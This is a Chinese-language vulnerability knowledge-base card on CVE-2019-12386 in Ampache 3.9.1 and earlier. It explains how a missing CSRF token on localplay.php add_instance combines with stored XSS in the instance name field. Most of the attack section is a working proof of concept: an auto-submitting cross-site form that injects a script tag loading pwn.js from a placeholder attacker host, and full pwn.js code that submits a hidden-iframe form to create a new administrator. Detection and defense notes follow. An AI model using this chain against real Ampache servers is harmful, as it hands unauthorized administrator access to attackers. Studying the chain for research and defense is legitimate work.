---
id: web-generic-csrf-ampache-localplay-no-token-name-stored-xss-admin-create
title: Ampache <=3.9.1 localplay.php 添加实例无 CSRF Token + name 字段存储型 XSS 组合：自动提交表单注入脚本，在管理员会话内经 iframe 调 users.php 新建管理员（CVE-2019-12386）
type: scenario
domain: web
path: web/generic/csrf
technique: ampache-localplay-csrf-stored-xss-admin-create
tags:
- php
- ampache
- csrf
- stored-xss
- cve
- admin
- iframe
cve:
- CVE-2019-12386
severity: high
confidence: medium
status: verified
created: '2026-12-14'
updated: '2026-12-14'
affected_versions: Ampache <= 3.9.1
verification:
  verified_by: V1276
  verified_at: '2026-12-14T22:35:30+08:00'
  notes: 已对照原文核对：localplay.php add_instance 无 CSRF token、name 字段未转义导致存储型 XSS、PoC 表单与 pwn.js 经 iframe 打开 admin/users.php?action=show_add_user 填写 username/email/password_1/password_2/access=100 并 submit、CVE-2019-12386 及 Ampache<=3.9.1 均与原文一致；frontmatter 无 sources/source_url；未验证点：未实机复现。
url: /docs/web/generic/csrf/web-generic-csrf-ampache-localplay-no-token-name-stored-xss-admin-create/
draft: false
kb_aliases:
- CVE-2019-12386
- Ampache CSRF
- Ampache 存储型XSS
- localplay.php add_instance
- 实例 name 存储型XSS
- CSRF+XSS 组合建管理员
---

## 一句话结论

Ampache <= 3.9.1 的 `localplay.php?action=add_instance` 既没有 CSRF Token，渲染实例 `name` 字段时又不转义 HTML；攻击者构造自动提交的跨站表单，在 `name` 里塞入 `<script src=//attacker/pwn.js>`，诱导已登录管理员访问后，请求带着管理员会话成功添加实例、存储的脚本在响应页执行，再借管理员身份用隐藏 iframe 打开 `/admin/users.php?action=show_add_user` 填写并提交新增管理员表单，即可在后台写入一个攻击者可控的管理员账号（CVE-2019-12386）。

## 原理

- **无 CSRF Token**：`localplay.php` 的 `add_instance` 是状态变更操作，但表单/接口没有 token/验证码，服务端只凭会话 Cookie 识别管理员、不校验请求来源；跨站表单 POST 会自动携带目标域会话，后端看来与管理员本人操作无区别。
- **存储型 XSS**：实例 `name` 字段在页面渲染时未做 HTML 转义，`<script src=...>` 被原样输出执行。由于实例是持久化对象，脚本会在渲染该实例的页面中反复触发（存储型）。
- **组合链**：CSRF 表单的 `name` 值同时是 XSS 载荷。管理员被诱导访问攻击者页面 → 自动提交表单到 `add_instance` → 响应/实例列表页触发存储型 XSS → 脚本在 ampache 源内以管理员会话执行 → 同源 iframe 打开后台"添加用户"页，脚本直接给表单字段赋值（用户名、邮箱、密码、`access=100`）并 `submit()`，完成管理员创建。
- 之所以要组合：单独 CSRF 只能"替管理员执行已有界面操作"，若添加实例页面本身不含"建管理员"功能，就需要借助 XSS 把攻击面扩展到任意后台操作；单独 XSS 需要注入点，CSRF 正好提供了写入 `name` 的免交互通道。

## 触发条件

- 目标为 Ampache <= 3.9.1，`localplay.php?action=add_instance` 可用且无 CSRF Token。
- 攻击者能诱导已登录的管理员访问其控制/可嵌入页面的站点（社工）。
- 浏览器允许跨站表单自动提交（默认允许），管理员会话 Cookie 为常规会话 Cookie（非 SameSite=Strict 严格阻断）。
- 存储型 XSS 在实例渲染页触发，且管理员后台 `users.php?action=show_add_user` 表单字段名与脚本赋值一致。

## 利用步骤

1. 攻击者页面放置自动提交表单：`action` 指向 `https://<AMPACHE>/localplay.php?action=add_instance`，`name` 字段填 `<script src=https://<ATTACKER>/pwn.js></script>`，其余字段（host/port/password）填任意值。
2. 表单以 POST 提交到目标；请求携带管理员会话，实例被创建，`name` 中的脚本随实例渲染执行。
3. `pwn.js` 创建隐藏 iframe 指向 `/admin/users.php?action=show_add_user`，等待页面加载后取表单，设置 `username=NewAdmin`、`email=攻击者邮箱`、`password_1/password_2=admin`、`access=100`，调用 `submit()`。
4. 浏览器以管理员会话提交新增用户表单，后台出现新的管理员账号；攻击者用该账号登录。

## PoC

```html
<!-- 攻击者页面：自动提交，name 即存储型 XSS 载荷 -->
<html><body>
<form action="https://[AMPACHE]/localplay.php?action=add_instance" method="POST">
  <input type="hidden" name="name" value="<script src=https://[ATTACKER]/pwn.js></script>" />
  <input type="hidden" name="host" value="foobar" />
  <input type="hidden" name="port" value="6666" />
  <input type="hidden" name="password" value="foobar" />
  <input type="submit" value="Pwn!" />
</form>
<script>document.forms[0].submit();</script>
</body></html>
```

```javascript
// pwn.js：在管理员会话内经同源 iframe 提交"添加用户"表单
function pwned() {
  var ifr = document.getElementById("pwn");
  var target = ifr.contentDocument.getElementsByTagName("form")[2];
  target.username.value = "NewAdmin";
  target.email.value = "attacker@example.com";
  target.password_1.value = "admin";
  target.password_2.value = "admin";
  target.access.value = "100";
  target.submit();
}
var iframe = document.createElement('iframe');
iframe.setAttribute("src", "https://[AMPACHE]/admin/users.php?action=show_add_user");
iframe.setAttribute("id", "pwn");
iframe.setAttribute("style", "display:none");
document.body.appendChild(iframe);
setTimeout(pwned, 3000);
```

## 变体与关联

- 若目标部署了 `SameSite=Lax/Strict` 或校验 `Origin/Referer`，CSRF 通道可能被阻断；此时可尝试 GET 型状态变更或同站 XSS 入口。
- 与"CSRF 直接调用建管理员接口"类卡的区别：本链的 CSRF 目标是不含建用户功能的 `add_instance`，建管理员动作由存储型 XSS 在源内完成，属于"CSRF 写 XSS → XSS 提权"的两段式组合。
- 与"CSRF 导入表单触发存储型 XSS"类卡的区别：本卡不依赖文件导入格式，XSS 载荷随普通实例字段落库并在渲染页执行。
- 关联：同版本还存在未授权 SQL 注入（CVE-2019-12385）与弱随机重置密码问题，可作为不依赖社工的替代接管路径。

## 检测与防御

- 检测：`localplay.php?action=add_instance` 的跨站来源提交、`name` 字段含 `<script`/事件处理器等内容；管理员会话中出现非本人操作的 `users.php` 新增用户提交。
- 防御：所有状态变更接口加 CSRF Token 并校验 `Origin/Referer`；输出 `name` 等字段时 HTML 实体转义；对管理员操作增加二次确认；会话 Cookie 设置 `SameSite=Lax/Strict`。
- 边界：CSRF 与 XSS 任一环节被修复都能打断整条链，但两者需同时修复才能覆盖其它组合路径。
